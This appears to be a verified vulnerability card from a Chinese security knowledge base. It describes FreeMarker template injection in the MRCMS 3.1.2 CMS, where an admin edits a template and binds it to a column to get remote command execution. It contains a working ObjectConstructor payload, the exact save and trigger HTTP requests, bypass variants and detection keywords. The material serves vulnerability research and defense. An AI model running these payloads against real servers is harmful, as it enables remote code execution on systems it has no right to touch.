---
id: web-generic-ssti-mrcms-template-edit-freemarker-column-render
title: MRCMS 后台文件管理改模板 + 栏目绑定模板渲染：FreeMarker ObjectConstructor 模板注入 RCE
type: scenario
domain: web
path: web/generic/ssti
technique: mrcms-template-edit-freemarker-column-render-ssti
tags:
- web
- ssti
- freemarker
- java
- mrcms
- cms
- rce
- template
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1178
  verified_at: '2026-12-13T18:11:23+08:00'
  notes: 已对照原文与关键截图核对 文件管理写入themes/flatweb/test.html的ObjectConstructor载荷 栏目绑定模板访问xxx.html触发template.process弹计算器 均与卡片一致 原文未声明受影响区间 未设置version 无source字段
url: /docs/web/generic/ssti/web-generic-ssti-mrcms-template-edit-freemarker-column-render/
draft: false
kb_aliases:
- MRCMS 模板注入
- mushroom FreeMarker RCE
- ObjectConstructor new
- 栏目模板 test.html
- template.process 注入
- 文件管理改模板
---

## 一句话结论

MRCMS（mushroom）3.1.2 后台“文件管理”可直接编辑主题目录下的模板文件，栏目管理又能为栏目指定“栏目模板”；当栏目被访问时，`DispatcherServlet → WebApp → DataView.process(param.template) → template.process(root, writer)` 会用 FreeMarker 解析该模板，写入 `<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","calc.exe").start()}` 即可执行任意命令。

## 原理

- MRCMS 使用 FreeMarker 2.3.28（pom 依赖）做页面模板；模板文件放在 `/themes/<主题>/` 等目录，后台“文件管理”功能提供模板文件编辑/保存，保存内容不做语法或危险 API 限制。
- 栏目管理里“栏目模板”下拉允许把栏目绑定到某个模板文件（如 `test.html`）；栏目地址（如 `xxx`）决定访问路径（`/xxx.html`）。
- 访问栏目页面时，请求由自研 `DispatcherServlet` 处理：`doGet → progress → new WebApp(...).start() → 按 URL 取数据 → DataView.process(param.template)`，最终执行 FreeMarker 的 `template.process(root, writer)` 渲染模板。
- FreeMarker 旧版默认允许 `ObjectConstructor` 在模板内实例化任意 Java 类。`<#assign value="freemarker.template.utility.ObjectConstructor"?new()>` 得到构造器对象，`${value("java.lang.ProcessBuilder","calc.exe").start()}` 即构造并启动进程；一切发生在模板求值阶段，无需上传可执行文件。
- 这条链把两个后台功能（模板文件编辑 + 栏目模板绑定）组合成“可控模板内容 + 可控触发路由”，因此即使没有文件上传/写 webshell 权限，也能直接 RCE。

## 触发条件

- MRCMS/mushroom 3.1.2（审计版本），使用 FreeMarker 渲染页面模板。
- 攻击者拥有后台权限，能访问文件管理并修改主题模板文件，且能在栏目管理中编辑栏目/选择模板（默认 admin/1 实验账号）。
- 模板目录对 Web 进程可写；栏目访问路径可正常渲染（页面静态化/缓存未阻断）。

## 利用步骤

1. 登录后台，进入“文件管理”，找到主题模板目录（如 `/themes/flatweb`），编辑/新建模板文件（如 `test.html`）。
2. 写入 FreeMarker payload（见 PoC）。保存成功。
3. 进入“栏目管理”，编辑或新建栏目：栏目名称任意，栏目模板选择 `test.html`，栏目地址设为如 `xxx`。
4. 访问 `http://<target>/xxx.html`，触发模板解析，命令执行（案例弹出计算器，页面同时回显 `java.lang.ProcessImpl@...`）。
5. 若页面有缓存/静态化，删除缓存或换新模板名/栏目地址重试。

## PoC

```html
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","calc.exe").start()}
```

```text
# 保存请求（后台文件管理）
POST /mrcms/admin/file/saveFile.do HTTP/1.1
Content-Type: application/x-www-form-urlencoded

path=/themes/flatweb&name=test.html&data=<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","calc.exe").start()}

# 栏目绑定后访问
GET /xxx.html HTTP/1.1
```

实测环境：FreeMarker 2.3.28，访问 `http://127.0.0.1:8080/xxx.html` 弹出计算器。

## 变体与关联

- 关联：[[web-generic-ssti-mcms-template-edit-freemarker-rce]]、[[web-generic-ssti-fastcms-template-edit-freemarker-rce]] 等“CMS 后台模板编辑 → FreeMarker RCE”同族卡；本卡是 MRCMS 的模板编辑 + 栏目模板绑定入口。
- 关联：文件管理同时存在任意文件写入（可写 jspf/jspx 马，见 [[web-generic-file-upload-mrcms-file-manager-jspf-traversal-webshell]]），与模板注入互为替代。
- 变体：若 `ObjectConstructor` 被禁用，可尝试 FreeMarker `Execute`/`?api` 等其他 built-in（取决于版本与 configuration）；框架把模板名当参数时也可用 `template.process` 的其他入口。
- 边界：模板目录只读、后台权限缺失、FreeMarker 配置启用 safer resolver/关闭 api_builtin 时失效；栏目缓存/静态化可能延迟触发。

## 检测与防御

- 模板目录只读挂载，后台模板编辑需二次确认/审计；栏目模板选择做白名单，禁止绑定新写入的文件。
- FreeMarker 配置关闭 `ObjectConstructor` 等危险 built-in（`Configuration.setAPIBuiltinEnabled(false)`、SaferResolver/`TemplateClassResolver.ALLOWS_NOTHING_RESOLVER`），升级到受影响版本之外的安全配置。
- 检测：模板文件或请求中出现 `ObjectConstructor`、`?new()`、`FreeMarker`、`ProcessBuilder`、`Runtime` 等组合；后台文件保存接口对 `themes/` 目录的写入行为与模板内容变更。
